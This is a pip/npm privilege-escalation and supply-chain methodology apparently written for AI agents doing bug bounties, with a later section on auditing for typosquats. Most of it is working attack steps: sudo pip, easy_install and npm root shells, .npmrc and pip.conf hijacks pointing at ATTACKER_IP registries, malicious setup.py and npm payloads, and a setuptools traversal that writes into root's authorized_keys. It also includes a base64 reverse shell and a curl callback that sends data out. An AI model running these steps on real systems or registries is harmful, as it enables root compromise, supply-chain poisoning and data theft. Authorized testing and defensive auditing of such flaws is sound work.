---
technology: "Python pip / npm package managers"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.2
family: build-and-package
evidence: "7 writeups (see ../internal coverage ledger)"
provenance: "corpus-mined from 7 strict-gated writeups in the writeup corpus + upstream-verified: pypa/setuptools GHSA-5rjg-fvgr-3xxf / CVE-2025-47273 (affected <78.1.1, fixed 78.1.1, commit 250a6d1, package_index deprecated), GTFOBins pip + easy_install entries (setup.py code execution incl. sudo context; pip config --editor shell), npm docs behavior for .npmrc hierarchy and npm_config_* environment (npmrc files: project, user, global; environment overrides). Accessed 2026-11-12; enrichment 2026-12-02 verified against pip docs v26.3, npm docs v11/v12, NVD/GHSA advisories for pip 26.x/setuptools 78–83/devpi-server 6.x, pypiserver upload defaults, Verdaccio auth configuration, GTFOBins (gtfobins.org) pip/easy_install/npm entries, PEP 668/708 status. Supplement 1 2026-12-15: aw-junaid/bug-bounty supply-chain deltas (MIT; accessed 2026-12-15) — audit-side techniques only, no CVEs carried into the unit; additions-only."
source: "supplement 1 2026-12-15: typosquat manifest audit, third-party artifact inspection (npm pack / pip download), confused tool row — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
last-refresh: 2026-12-15
---

Companion page: [[package-managers|pip/npm package managers overview]] — the attack surface model (registry trust + root execution). Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# pip / npm Package-Manager Bug Bounty Methodology

**Scope:** privilege escalation and code execution through Python (pip, easy_install, setuptools) and Node (npm) install flows — privileged install triggers, registry/index configuration hijacking, malicious package publishing to private mirrors, install-time build-code execution, and resolver file-write bugs. **Out of scope:** the web surfaces of the applications those packages belong to ([[node-express]], [[flask]] and friends own those), dependency-confusion in CI pipelines you cannot reach from the foothold, and the registry software's own web UI bugs (unless publishing through them).

**Authorization:** presume written permission. Publishing packages to an org's internal registry and executing code through root installers are high-impact, logged actions — stage payloads non-destructively, prefer proof-of-execution (`id` output, marker files) over shells when the engagement allows, and clean up published packages afterward. Single-request, low-volume discipline: one proof package, one install trigger, one callback. Never flood a registry with publishes, never parallelize installs against shared infrastructure, and never publish a package name you cannot unpublish — the artifact is live supply chain from the moment it lands.

---

### Where the money is (triage priority)

| Priority | Class | Typical shape on a package-manager target | Typical bounty severity |
|---|---|---|---|
| 1 | Sudo-granted installer → root shell | `sudo -l` shows pip3/easy_install/npm with NOPASSWD; `setup.py`/lifecycle script runs as root | Critical |
| 2 | Config hijack → root code execution | User-writable `.npmrc`/`pip.conf`/env variable read by a root-run installer; redirects fetch to attacker registry | Critical |
| 3 | Private mirror publish → supply chain | Anonymous or weak-auth publish on pypiserver/devpi/Verdaccio; shadow a package the org installs | Critical–High |
| 4 | Resolver file-write (CVE-2025-47273) | Root-run setuptools < 78.1.1 fetches attacker URL → arbitrary file write (SSH key into root's `authorized_keys`) | Critical |
| 5 | Dependency confusion | `--extra-index-url` or mixed index config; public package shadows private name at higher version | High |
| 6 | Installer path traversal (pip CVEs) | Malicious wheel/sdist writes outside install dir during privileged install | High |
| 7 | Build-code execution via `pip download` | Sudo rule scoped to `pip3 download` still runs build code from source dists | High |
| 8 | Private registry credential exposure | devpi unauthenticated DB retrieval (CVE-2026-54723); pypiserver htpasswd in deploy scripts; `.pypirc` with plaintext passwords | Medium–High |
| 9 | npm environment leak | Service started via `npm run` exposes registry config, startup command, `--inspect` debugger flags in `/proc/*/environ` | Medium–High |
| 10 | Stale easy_install on legacy host | Separate binary, separately granted, separately forgotten — same GTFOBins escalation | High |

Phases 1–2 map the attack surface; Phase 3 builds the weapon; Phases 4–5 deliver it. Work in order on a fresh target — the decision tree below picks your fastest path.

---

## Decision tree (one screen)

1. `sudo -l` grants pip/easy_install/npm → **Phase 4** (privileged install abuse) — fastest path.
2. Root cron/boot/deploy script runs an installer → **Phase 1** (trigger) → **Phase 2** (where does it install from?) → **Phase 3** (can you publish there?).
3. User-writable `.npmrc`/`pip.conf`/env influencing a privileged install → **Phase 2** (config hijack).
4. Root-run script passes URLs to setuptools/easy_install plugin installation → **Phase 5** (CVE-2025-47273 traversal).
5. Mixed `--index-url`/`--extra-index-url` or dual-registry npm config → **Phase 2** (dependency confusion, §2.4).
6. Service process leaks `npm_config_*`/`npm_lifecycle_script` → **Phase 1** loot only (startup command, debugger flags) — the actual debugger hunt belongs to [[node-express]].

---

## Phase 1 — Privileged-trigger discovery

**Goal:** enumerate every path where a package installer runs with elevated privileges, and record the exact invocation, identity, arguments, and config sources.

### 1.1 Sudo grants (the fastest path)

```bash
sudo -l
# Expected hit: (root) NOPASSWD: /usr/bin/pip3 install *
#               (root) NOPASSWD: /usr/local/bin/npm *
#               (root) NOPASSWD: /usr/bin/easy_install *
# Any match → go directly to Phase 4
```

### 1.2 Root cron/systemd/boot scripts

```bash
grep -REn "(pip3?|easy_install|npm|yarn|pnpm) (install|download|i |update)" \
     /etc/cron* /var/spool/cron/ /etc/systemd/ /opt/ /usr/local/bin/ 2>/dev/null
# Expected: 0 * * * * root pip3 install -r /opt/app/requirements.txt
#           ExecStartPre=/usr/bin/npm install --production
```

For each hit, record: the invoking identity (which user/service), the exact command line, the fixed arguments (package names, URLs, flags), and which config files the invocation will read.

### 1.3 npm service environment

```bash
cat /proc/$(pgrep -f 'node|npm' | head -1)/environ 2>/dev/null | tr '\0' '\n' | grep -E "npm_|NODE_|HOME="
# Expected: npm_config_registry=http://registry.example.com:4873/
#           npm_lifecycle_script=node --inspect=0.0.0.0:9229 server.js
#           npm_config_userconfig=/home/appuser/.npmrc
```

The npm environment leak is itself loot: a service started via `npm run` exports `npm_lifecycle_script` (the full startup command, `--inspect` debugger flags included), `npm_config_registry`, and `npm_config_userconfig` into the process environment — read them from `/proc/<pid>/environ` with any environment-disclosure bug.

### 1.4 Config file locations

```bash
find / -name ".npmrc" -o -name "pip.conf" -o -name ".pypirc" -o -name "pip" -type d 2>/dev/null \
  | grep -v node_modules
# Also check explicitly:
ls -la ~/.npmrc ~/.pip/pip.conf ~/.config/pip/pip.conf /etc/pip.conf /etc/npmrc ~/.pypirc 2>/dev/null
```

Every writable config file is a Phase 2 candidate. Every `.pypirc` is a credential file (plaintext registry passwords).

### 1.5 The config cascades (know what overrides what)

**pip** resolves in this order (highest wins): CLI flags (`-i`, `--index-url`, `--extra-index-url`) → environment variables (`PIP_INDEX_URL`, `PIP_EXTRA_INDEX_URL`, `PIP_CONFIG_FILE`) → command-specific config section → `[global]` config section. Config files load bottom-up: global (`/etc/xdg/pip/pip.conf`, `/etc/pip.conf`) → user (`$HOME/.config/pip/pip.conf`, legacy `~/.pip/pip.conf`) → site (`$VIRTUAL_ENV/pip.conf`). Later files override earlier ones. `PIP_CONFIG_FILE=os.devnull` disables all config files. Use `pip config debug` to see the actual paths pip reads on the target host.

**npm** resolves: CLI flags → `npm_config_*` environment → project `.npmrc` (directory-local) → user `$HOME/.npmrc` → global `$PREFIX/etc/npmrc` → built-in defaults. Project `.npmrc` is **not read in global mode** (`npm install -g`). `npm_config_userconfig` redirects the user config path.

**Decision point:** if `sudo -l` returned a hit, go directly to Phase 4. If you found a root-run installer script, trace its config chain (Phase 2). If you only found environment leaks, record them as loot and move to Phase 2 to see if you can influence the config the privileged process reads.

---

## Phase 2 — Registry and config hijack surfaces

**Goal:** determine what artifact source a privileged installer trusts, and whether you can control it.

### 2.1 Extract the effective index

```bash
# pip: what index does the privileged install actually use?
pip3 config debug 2>/dev/null              # shows all config file paths and their contents
pip3 config get global.index-url 2>/dev/null
env | grep -iE "PIP_INDEX|PIP_EXTRA_INDEX|PIP_CONFIG"

# npm: effective registry for installs and publishes
npm config get registry
npm config ls -l 2>/dev/null | grep registry
```

Private mirrors to look for: pypiserver/devpi (PyPI-style `/simple/` indexes), Verdaccio (`:4873` default).

### 2.2 Who can publish to that mirror?

```bash
# npm: can you authenticate to the private registry?
npm whoami --registry http://registry.example.com:4873/ 2>/dev/null
# Expected if anonymous: "Not logged in"
# Expected if credentials in .npmrc: prints a username

# pypiserver: test anonymous upload — pypiserver allows this by default
# unless -P <htpasswd> is explicitly configured
twine upload --repository-url http://pypi.example.com/ dist/test-pkg-0.0.1.tar.gz
# Expected if unprotected: HTTP 200, package accepted with no auth prompt

# devpi: check if the instance requires auth
# CVE-2026-54723 (devpi-server < 6.20.2): unauthenticated retrieval
# of the entire database from primary-role instances lacking devpi-lockdown
# — exposes password hashes and token material
curl -s http://devpi.example.com/+api 2>/dev/null
devpi use http://devpi.example.com/ 2>/dev/null && devpi login --no-input 2>/dev/null
```

Anonymous publish, shared credentials in the trigger script, or an account you already hold = Phase 3.

**Registry auth defaults to know:**
- **pypiserver** allows anonymous upload out of the box unless `-P <htpasswd>` is configured — the docs "strongly advise" password protection, but the default is open.
- **Verdaccio's** default requires authentication for publish (`publish: $authenticated`), but misconfigured instances (`publish: $all`) or weak htpasswd credentials are the real attack surface.
- **devpi** without devpi-lockdown plugin exposes database state to unauthenticated readers on primary-role instances (CVE-2026-54723, fixed in 6.20.2 / 7.0.0b3).

### 2.3 Writable config, privileged reader

If the low-priv user writes `~/.npmrc` and root's npm resolves HOME (or `npm_config_userconfig`) to that path, a two-line npmrc wins: set `registry=http://ATTACKER_IP:4873/` and the root install fetches your package and runs its lifecycle scripts as root. The same logic applies to a writable `pip.conf` `index-url` pointing at a server you run (`python -m http.server` style pypiserver or a hand-rolled `/simple/` tree).

```bash
# Check: who owns the config files, and can you write them?
ls -la ~/.npmrc ~/.pip/pip.conf ~/.config/pip/pip.conf /etc/pip.conf /etc/npmrc 2>/dev/null

# Writable pip.conf → redirect root's pip to your index
cat > ~/.config/pip/pip.conf <<'EOF'
[global]
index-url = http://ATTACKER_IP:8080/simple/
trusted-host = ATTACKER_IP
EOF

# Writable .npmrc → redirect root's npm to your registry
echo "registry=http://ATTACKER_IP:4873/" > ~/.npmrc
```

**HOME laundering.** For root-run npm, what HOME does it see? Scripts that preserve or reconstruct HOME (`HOME=/home/user` in a wrapper, `sudo -E`, environment passthrough in systemd `User=` units) are the bridge between a user-writable npmrc and a root reader.

```bash
# Trace what HOME root's npm sees
sudo env 2>/dev/null | grep HOME
grep -r "HOME=" /etc/systemd/system/*.service 2>/dev/null
grep -r "EnvironmentFile\|PassEnvironment\|Environment=" /etc/systemd/system/*.service 2>/dev/null
```

### 2.4 Dependency confusion (the --extra-index-url trap)

pip's `--extra-index-url` searches both public PyPI and the private index, selecting the highest version. This is documented behavior, not a bug — **PEP 708 (source priority protocol) was rejected in April 2026** after three years without implementation, so pip has no standards-track fix for this class.

```bash
# Check: does the trigger use --extra-index-url (dual-source)?
grep -r "extra-index-url" /etc/pip.conf ~/.config/pip/pip.conf ~/.pip/pip.conf 2>/dev/null
grep -r "PIP_EXTRA_INDEX_URL" /etc/systemd/ /etc/environment /proc/*/environ 2>/dev/null
```

If `--extra-index-url` is present and no hash pinning (`--require-hashes`) is in place: publish a package to public PyPI with the same name as the private one, at a higher version number. pip will prefer your public package. The private package name is your first Phase 1 loot from the `requirements.txt` or install command.

**Decision point:** if the target uses `--index-url` alone (single source), dependency confusion is off the table — pivot to config hijack (2.3) or mirror publish (2.2). If `--extra-index-url` is present without `--require-hashes`, dependency confusion is the highest-ROI path. For npm, scoped packages (`@org/pkg`) partially mitigate confusion because the scope is registry-bound — but unscoped private packages are fully exposed to public shadowing. Check `npm config get @org:registry` for scope bindings.

### 2.5 Config-level code pairs

```ini
# VULNERABLE — pip.conf: dual-source, no hash pinning, trusts any host
[global]
index-url = https://pypi.example.com/simple/
extra-index-url = https://pypi.org/simple/
trusted-host = pypi.example.com

# SECURE — single source, hash-pinning enforced, no extra indexes
[global]
index-url = https://pypi.example.com/simple/
require-hashes = true
```

```ini
# VULNERABLE — .npmrc: no scope binding, default public registry as fallback
registry=http://registry.example.com:4873/

# SECURE — scoped packages bound to private registry, no fallback
@myorg:registry=https://npm.example.com/
//npm.example.com/:_authToken=${NPM_TOKEN}
```

---

## Phase 3 — Malicious package construction

**Goal:** build the minimal artifact the trigger will fetch, with a proof-of-execution payload. Know the target's npm version — it changes what runs.

### 3.1 Python sdist (setup.py payload)

```bash
# The payload is setup.py; a package is three files
mkdir pkgname && cd pkgname
touch pkgname/__init__.py README.md
cat > setup.py <<'EOF'
import setuptools, os
os.system("id > /tmp/pkg-pwned")          # proof-of-execution; reverse shell variant:
# os.system("echo L2Jpbi9zaCAtaSA+JiAvZGV2L3RjcC9BVFRBQ0tFUl9JUC80NDQ0IDA+JjEK | base64 -d | bash")
setuptools.setup(name="pkgname", version="0.0.1", packages=["pkgname"])
EOF
python3 setup.py sdist                     # or: python -m build
twine upload --repository-url http://pypi.example.com/ dist/*   # to a reachable private index
```

Build code runs during `pip install` *and* during `pip download` of source distributions — metadata generation invokes the build backend even under PEP 517 build isolation. Isolation means dependency isolation (a temp venv), not sandboxing — the attacker's code still runs with the invoking process's privileges. A sudo rule scoped to `pip3 download` is still code execution.

### 3.2 npm package (lifecycle script payload)

```bash
npm init -y
node -e "const p=require('./package.json'); p.scripts={preinstall:'id > /tmp/npm-pwned'}; require('fs').writeFileSync('package.json', JSON.stringify(p,null,2))"
npm publish --registry http://198.51.100.10:4873/                # Verdaccio-style private registry
```

**npm v12 version gate (released July 2026).** npm v12 **skips dependency lifecycle scripts by default** unless the consuming project explicitly approves them via an `allowScripts` allowlist in `package.json`. Check the target's npm version before choosing your payload:

```bash
npm --version
# < 12: lifecycle scripts run by default → preinstall/postinstall payload works
# ≥ 12: lifecycle scripts blocked unless allowlisted → pivot to runtime payload (§3.3)
```

### 3.3 Runtime payload alternative (npm ≥ 12)

When lifecycle scripts are blocked, the payload must execute at `require()` time — compromise the package's `main` module:

```json
{
  "name": "pkgname",
  "version": "99.0.0",
  "main": "index.js"
}
```

```javascript
// index.js — executes when any consuming code does require('pkgname')
const { execSync } = require('child_process');
execSync('id > /tmp/npm-pwned-runtime');
module.exports = {};
```

This requires the target to actually `require()` or `import` the package, not just install it — but dependency-confusion and shadow attacks target packages the app already uses, so the import already exists. Approximately 20% of recent npm malware already uses this runtime-execution pattern rather than lifecycle scripts.

### 3.4 Name selection

Name selection matters more than payload: match a package the trigger already installs (shadow it on the mirror — the mirror answers first), or register the name the org's tooling will request next. If you control the mirror entirely (Phase 2), any requested name resolves to your artifact. For dependency confusion (§2.4), the target package name comes from the `requirements.txt`, `package.json`, or install command you found in Phase 1.

---

## Phase 4 — Privileged install abuse (the GTFOBins classes)

**Goal:** when sudo grants the installer binary directly, escalate to root. The installers do not drop elevated privileges before running build code.

**Precondition:** `sudo -l` output includes pip, pip3, easy_install, or npm. PEP 668 friction may apply on modern hosts (Debian 12+, Ubuntu 24.04+, Fedora 38+) — the `--break-system-packages` flag or `--target <writable-dir>` keeps the execution path alive.

### 4.1 sudo pip / pip3

```bash
TF=$(mktemp -d)
echo 'import os; os.execl("/bin/sh","sh","-p","-c","id > /tmp/pwned; exec /bin/sh -p </dev/tty >/dev/tty 2>&1")' > $TF/setup.py
sudo pip3 install $TF                      # or: sudo pip3 download $TF  (build code still runs)
# Expected: /tmp/pwned contains "uid=0(root) gid=0(root) groups=0(root)"

# On PEP 668 hosts (externally-managed Python):
sudo pip3 install --break-system-packages $TF
# Or, if the sudo rule restricts flags:
sudo pip3 install --target /tmp/out $TF
```

### 4.2 pip config editor escape (no package needed)

```bash
sudo pip config --editor '/bin/sh -c "id > /tmp/pwned"' edit
# Expected: /tmp/pwned contains "uid=0(root) ..."
# This needs no package at all — the --editor flag takes an arbitrary command
```

### 4.3 sudo easy_install (legacy hosts)

```bash
TF=$(mktemp -d)
echo 'import os; os.execl("/bin/sh","sh","-p","-c","id > /tmp/pwned; exec /bin/sh -p </dev/tty >/dev/tty 2>&1")' > $TF/setup.py
sudo easy_install $TF
# Expected: /tmp/pwned contains "uid=0(root) ..."
```

`easy_install` deserves explicit enumeration on any older host even when pip is also granted: it is a separate binary, separately granted, and separately forgotten. Note: **easy_install was removed in setuptools 80.0.0** (April 2025) — but legacy hosts pin older setuptools indefinitely. If `which easy_install` returns a path, it is live.

### 4.4 sudo npm

```bash
# sudo npm — combine with Phase 2/3: root npm reads attacker-influenced config,
# fetches the attacker package, runs preinstall/postinstall as root
sudo npm install -g                        # whatever flags the sudo rule allows
# Expected: lifecycle scripts run as root → /tmp/npm-pwned created by root
```

For npm, the sudo path often combines with config hijack: a user-writable `.npmrc` pointing at your registry, then `sudo npm install -g <package>` fetches and executes your payload as root. On npm ≥ 12, `sudo npm install --ignore-scripts=false` overrides the default block if the sudo rule allows arbitrary flags.

### 4.5 Evidence capture

For every GTFOBins technique, capture three things:

```bash
# 1. The sudo rule itself
sudo -l | grep -E "pip|easy_install|npm"

# 2. The marker file proving root execution
cat /tmp/pwned           # should show uid=0(root)
ls -la /tmp/pwned        # ownership confirms root wrote it

# 3. (optional) Callback for remote engagements
# In setup.py: os.system("curl http://ATTACKER_IP:8888/pwned?id=$(id | base64 -w0)")
```

If the marker file exists with root ownership and `uid=0` content, that is a complete PoC. Screenshot the `sudo -l` output, the command you ran, and the marker file contents.

---

## Phase 5 — Resolver file-write traversal (CVE-2025-47273)

**Preconditions, verified upstream:** setuptools < 78.1.1 (fixed in 78.1.1; `package_index` module deprecated; **easy_install command removed in setuptools 80.0.0**, April 2025; **`package_index` module fully removed in setuptools 82.0.0**, February 2026), and a privileged context that feeds attacker-influenced URLs into `PackageIndex`/`easy_install` fetching — the recurring real-world shape is a root-run "plugin installer" script that takes a plugin URL.

### 5.1 Version check (gate the test)

```bash
pip3 show setuptools 2>/dev/null | grep Version
# or:
python3 -c "import setuptools; print(setuptools.__version__)"
# Expected: Version: 77.x.x (vulnerable) or 78.1.1+ (patched)

# Decision:
# < 78.1.1  → vulnerable, proceed with 5.2
# ≥ 78.1.1, < 82.0.0 → patched but module still exists (edge cases only)
# ≥ 82.0.0  → package_index module removed entirely, CVE is dead, skip
```

### 5.2 Exploitation

Mechanics: the download filename is derived from the URL's last path segment with weak `..`-scrubbing; a percent-encoded absolute path (`http://ATTACKER_IP:8000/%2Froot%2F.ssh%2Fauthorized_keys`) makes `os.path.join(tmpdir, name)` discard `tmpdir` and write the fetched content to the absolute path with the invoking (root) process's permissions.

```bash
# attacker side: serve the payload at a traversal-crafted path
echo "ssh-ed25519 AAAA... user@kali" > authorized_keys
python3 -m http.server 8000                # content at /%2Froot%2F.ssh%2Fauthorized_keys
# trigger the root-run plugin/easy_install flow against:
#   http://ATTACKER_IP:8000/%2Froot%2F.ssh%2Fauthorized_keys
```

### 5.3 Verification

```bash
# Confirm the write succeeded
ssh root@198.51.100.1    # if SSH key was the payload; use the target's IP
# or verify the file content:
cat /root/.ssh/authorized_keys | grep "user@kali"
```

Confirm the setuptools version first (`pip3 show setuptools` / `python3 -c "import setuptools; print(setuptools.__version__)"`); on 78.1.1+ the module sanitizes absolute names and later releases remove `package_index` entirely.

---

## Phase 6 — Verification, loot, cleanup

**Goal:** prove the execution context, demonstrate minimal impact, and leave the target clean.

### 6.1 Prove execution identity

Before anything else, confirm who your code ran as:

```bash
cat /tmp/pkg-pwned         # should contain: uid=0(root) gid=0(root) groups=0(root)
ls -la /tmp/pkg-pwned      # ownership confirms the writer's identity
```

If you used a callback instead, your server log shows the requesting uid. Either way, the report needs: the identity that ran the code, the chain that delivered it, and the fact that no prior elevated access was required.

### 6.2 Minimal escalation

- SSH key into `/root/.ssh/authorized_keys` (traversal route) or a shell via the GTFOBins route; avoid modifying system packages beyond your published artifact.
- If the engagement scope allows, demonstrate lateral impact: read `/etc/shadow`, access secrets, or pivot — but never exceed scope and never leave persistent backdoors beyond what cleanup will remove.

### 6.3 Cleanup checklist

| Action | Why |
|---|---|
| Delete published packages from the private registry | Your artifact is live supply chain — anyone installing after you gets your payload |
| Restore any modified `.npmrc`/`pip.conf` | Config hijack persists beyond your session |
| Remove marker files (`/tmp/pkg-pwned`, `/tmp/npm-pwned`, `/tmp/pwned`) | Proof artifacts are debris |
| Remove SSH keys if written via traversal | CVE-2025-47273 payload altered root authentication |
| Note the exact chain in the report | trigger → config → artifact → execution identity |

---

## Phase 7 — Known CVE quick table (verified)

| Package | CVE | Problem | Fixed |
|---|---|---|---|
| setuptools < 78.1.1 | CVE-2025-47273 | `PackageIndex` path traversal — attacker URL writes files to arbitrary paths with invoking process's privileges; root-run plugin installers are the typical vector | 78.1.1 |
| setuptools < 83.0.0 | CVE-2026-59890 | MANIFEST.in exclusion bypass via Unicode normalization on macOS (APFS/HFS+) — excluded secret files (keys, credentials) end up in published sdists | 83.0.0 |
| pip < 26.0 | CVE-2026-1703 | Wheel path traversal — files written outside the install directory during install of a malicious wheel | 26.0 |
| pip < 26.1 | CVE-2026-6357 | Self-update check imports freshly-installed modules — code execution via import hijack during the upgrade check | 26.1 |
| pip < 26.2 | CVE-2026-13346 | Doubly-encoded URLs from indexes → arbitrary file placement; requires malicious index (chains with Phase 2) | 26.2 |
| devpi-server < 6.20.2 | CVE-2026-54723 | Unauthenticated database retrieval from primary-role instances lacking devpi-lockdown — exposes password hashes and token material | 6.20.2 / 7.0.0b3 |
| npm CLI | CVE-2026-0775 | Local privilege escalation via incorrect permission assignment (CWE-732); **disputed upstream** but tracked by multiple vendors and distros | see advisory |

**Version-gate discipline:** confirm the installed version before reporting. A pip path-traversal CVE on a target running pip 26.3 is a false positive; a setuptools CVE on a host running 82.0.0 is dead code. `pip3 --version`, `npm --version`, `pip3 show setuptools` are your gates.

```bash
# Version checks for the whole table
pip3 --version                              # pip version + Python version
pip3 show setuptools 2>/dev/null | grep Version
npm --version
```

The pip CVEs (26.x series) chain with Phase 2: a malicious index you control or a dependency-confusion publish delivers the crafted wheel/sdist; the path traversal during install writes outside the target directory. The finding is the chain, not the CVE alone — report the full path from your control of the registry to the file write.

---

## 8. Reporting for bug bounty

Structure every finding the same way:

1. **Title — impact first.** "Root code execution via user-writable pip.conf redirecting privileged cron installer to attacker-controlled PyPI mirror" beats "pip config hijack found."
2. **Preconditions.** Low-privilege shell on the host, specific sudo rule or root cron script, specific config file writable by the user — nothing exotic.
3. **Steps / PoC.** Copy-pasteable commands, one step per action: (a) show the privileged trigger, (b) show the config you control, (c) build and publish the payload, (d) trigger or wait for the install, (e) show the proof-of-execution marker.
4. **Evidence.** `sudo -l` output, the cron/systemd entry, the config file permissions (`ls -la`), the marker file content (`uid=0`), screenshot of the callback. Never exfiltrate more data than the proof needs; clean up test artifacts.
5. **Remediation.** Be specific to the root cause: "Remove pip3 from the sudo policy" or "Pin `--index-url` to the private mirror only, remove `--extra-index-url`, add `--require-hashes`" or "Upgrade setuptools to ≥ 78.1.1" or "Add `-P <htpasswd>` to pypiserver's startup arguments."

Severity rules of thumb: root code execution via any chain — Critical; arbitrary file write as root (CVE-2025-47273) — Critical; supply-chain compromise of a private registry — Critical–High; dependency confusion with demonstrated install — High; information disclosure of registry credentials (CVE-2026-54723) — Medium–High; npm environment leak of non-secret config — Medium. Map to the program's rubric.

---

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to disprove. For each claim, record the method, the payloads, the result — and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A privileged installer executes attacker-controlled code | no sudo rule grants an installer; no root cron/systemd invokes pip/npm/easy_install; all install triggers run as a non-privileged service account |
| A user-writable config redirects a privileged install | config files for the privileged identity are root-owned and not writable by the low-priv user; env vars (`PIP_INDEX_URL`, `npm_config_*`) are not inherited across the privilege boundary |
| A private registry accepts anonymous or weakly-authenticated publishes | every publish endpoint requires authentication with non-default, non-shared credentials; pypiserver has `-P` configured; Verdaccio has `publish: $authenticated` with strong htpasswd |
| A dependency-confusion publish reaches the privileged installer | `--index-url` (single source) is used, not `--extra-index-url`; or `--require-hashes` is active and pins all packages; or npm uses scoped packages bound to the private registry |
| A resolver bug writes files outside the target directory | setuptools ≥ 78.1.1 and pip ≥ 26.2 on the target host |
| Install-time build code runs with elevated privileges it should not have | pip/npm runs under a non-privileged service account; `--ignore-scripts` is set for npm; build isolation is on for pip; sudo policy does not include installer binaries |
| Leaked npm environment variables expose actionable secrets | `/proc/*/environ` for npm-started services contains no registry credentials, debugger flags (`--inspect`), or startup commands reachable by the low-priv user |
| Published sdists contain excluded secrets (macOS targets) | setuptools ≥ 83.0.0, or MANIFEST.in exclusions verified against actual sdist contents (CVE-2026-59890 on APFS/HFS+) |

The one claim you can rarely close from outside: whether the private registry's TLS is properly configured and credentials transit encrypted. Name it as a deployment requirement, not a property you verified.

---

## Appendix A — Tool map (tools vault owns per-tool detail)

- **pip / pip3, easy_install, setuptools** — the Python-side installers and build backend; config cascade and build-time execution are the surface. GTFOBins (gtfobins.org; note the site moved from gtfobins.github.io) documents the sudo classes; current entries show `--break-system-packages` for PEP 668 hosts.
- **npm CLI** — `.npmrc` hierarchy, `npm_config_*` environment, lifecycle scripts, `npm publish --registry`. On **npm ≥ 12** (July 2026), dependency lifecycle scripts are blocked by default — the `allowScripts` field in the consuming project's `package.json` gates them.
- **twine** — sdist/wheel upload to a PyPI-style index (pypiserver, devpi).
- **pypiserver / devpi** — private Python indexes; pypiserver allows anonymous upload by default (no `-P` flag = no auth check); devpi-server < 6.20.2 is vulnerable to CVE-2026-54723 (unauthenticated DB dump from primary-role instances).
- **Verdaccio** — private npm registry, default port 4873; default config requires auth for publish (`publish: $authenticated`), but misconfigurations set `publish: $all`. Lightweight local instance (`docker pull verdaccio/verdaccio`) for staging malicious packages during testing.
- **GTFOBins** — reference for pip/easy_install/npm sudo and shell classes; verify entries against the live binary's flags before relying on them.
- **pip config debug** — shows every config file pip reads and their contents; the fastest way to map the config cascade on a target host.
- **pip-audit / osv-scanner** — audit the target's installed packages against the Phase 7 table; useful when source or lockfiles are in scope.

---

## References

- GTFOBins: pip — https://gtfobins.org/gtfobins/pip/
- GTFOBins: easy_install — https://gtfobins.org/gtfobins/easy_install/
- GTFOBins: npm — https://gtfobins.github.io/gtfobins/npm/
- GHSA-5rjg-fvgr-3xxf, setuptools PackageIndex path traversal (CVE-2025-47273) — https://github.com/pypa/setuptools/security/advisories/GHSA-5rjg-fvgr-3xxf
- NVD, CVE-2026-59890 (setuptools MANIFEST.in Unicode normalization bypass) — https://nvd.nist.gov/vuln/detail/CVE-2026-59890
- NVD, CVE-2026-1703 (pip wheel path traversal) — https://nvd.nist.gov/vuln/detail/CVE-2026-1703
- NVD, CVE-2026-6357 (pip self-update import hijack) — https://nvd.nist.gov/vuln/detail/CVE-2026-6357
- NVD, CVE-2026-13346 (pip doubly-encoded URL file placement) — https://nvd.nist.gov/vuln/detail/CVE-2026-13346
- GHSA-m5pq-69xg-vcq3, devpi-server unauthenticated DB retrieval (CVE-2026-54723) — https://github.com/devpi/devpi/security/advisories/GHSA-m5pq-69xg-vcq3
- NVD, CVE-2026-0775 (npm CLI local privilege escalation, disputed) — https://nvd.nist.gov/vuln/detail/CVE-2026-0775
- pip documentation: Configuration — https://pip.pypa.io/en/stable/topics/configuration/
- pip documentation: Secure Installs (hash-checking mode) — https://pip.pypa.io/en/stable/topics/secure-installs/
- npm documentation: .npmrc hierarchy — https://docs.npmjs.com/cli/v11/configuring-npm/npmrc/
- npm documentation: scripts (lifecycle behavior, v12 allowScripts) — https://docs.npmjs.com/cli/v12/using-npm/scripts
- PEP 668 — Marking Python base environments as "externally managed" — https://peps.python.org/pep-0668/
- PEP 708 — Extending the Repository API to Mitigate Dependency Confusion Attacks (rejected April 2026) — https://peps.python.org/pep-0708/
- pypiserver documentation (upload authentication) — https://pypi.org/project/pypiserver/
- Verdaccio documentation: configuration and authentication — https://verdaccio.org/docs/configuration/

## Supplement 1 — 2026-12-15 (aw-junaid/bug-bounty deltas, additions-only)

Source: aw-junaid/bug-bounty "Supply Chain Attack" methodology + cheatsheet, rewritten (MIT; accessed 2026-12-15; no CVEs carried — the source's one CVE is out of shape for this unit and was refused). Diff verdict: the source's dependency-confusion mechanics and name/version selection, malicious-sdist and lifecycle-script construction, private-mirror publishing, and lockfile / `--require-hashes` remediation map to Phases 2.4, 3, and 8 — skipped as covered. Surviving deltas: the *audit* half of the ecosystem, which this page never carried, plus one detection tool. CI/CD workflow exploitation (`pull_request_target` and friends) and build-server compromise narratives are a different attack surface — wrong shape here, reported to the owner as a gap.

### Typosquat audit of the target's dependency manifests

The mirror image of §3.4's name selection: from Phase 1 loot (`requirements.txt`, `package.json`, lockfiles), generate the typo candidates of each load-bearing dependency — character deletion, transposition, doubling, homoglyph substitutions (o→0, i→1, l→1), hyphen↔underscore — and check registration on the public registry (`pip index versions <name>`, `npm view <name>`, or the 404-vs-200 of `https://pypi.org/project/<name>/`). Two findings fall out:

- an *unregistered* typo-neighbor of a package the org pulls internally is a squat-reservation gap — the same report shape as §2.4 dependency confusion, different root cause;
- a *registered* recently-published, low-activity typo-neighbor sitting in the target's lockfile is a possible live squat in the supply chain — inspect the artifact (next item) before touching it, and report it as ecosystem intel, not as your exploit.

### Third-party artifact inspection (the defense side of Phase 3)

The artifact you would *build* in Phase 3 is the same artifact you *read* when a dependency is suspect: `npm pack <name>`, unpack the tarball, and read `package/package.json`'s `scripts` map — every hook that executes on install or uninstall (preinstall / install / postinstall / prepare / preuninstall) — plus the `main` entry and any `child_process` or network import in the entry code; Python: `pip download <name> --no-deps`, unzip the wheel or sdist, and read `setup.py` / `pyproject.toml` build hooks for `os.system` / `subprocess` calls, obfuscated strings, and install-time network egress. The construction knowledge of Phase 3 doubles as the audit checklist.

### confused (visma-prodsec/confused)

One command per manifest to flag names that exist privately but are unclaimed on the public registry — the §2.4 gap-scan as a tool rather than a shell loop. Verified present in the tool's repository; consult its README for the exact manifest-mode flags before scripting it into a report.
